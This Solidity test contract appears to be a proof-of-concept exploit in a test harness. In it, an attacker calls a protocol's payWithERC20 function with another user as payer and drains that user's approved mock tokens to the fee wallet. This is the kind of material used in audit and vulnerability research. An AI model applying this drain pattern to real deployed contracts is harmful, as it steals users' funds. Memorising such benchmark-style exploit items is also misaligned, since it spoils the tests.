// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    uint256 internal constant AMOUNT = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictimApproval();
        _attack();
    }

    function _setupVictimApproval() private {
        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }

    function _attack() private {
        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 beforeBal = mockToken.balanceOf(VICTIM);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, feeWallet);

        uint256 afterBal = mockToken.balanceOf(VICTIM);
        assertEq(beforeBal - afterBal, AMOUNT, "victim did not lose funds");
    }
}
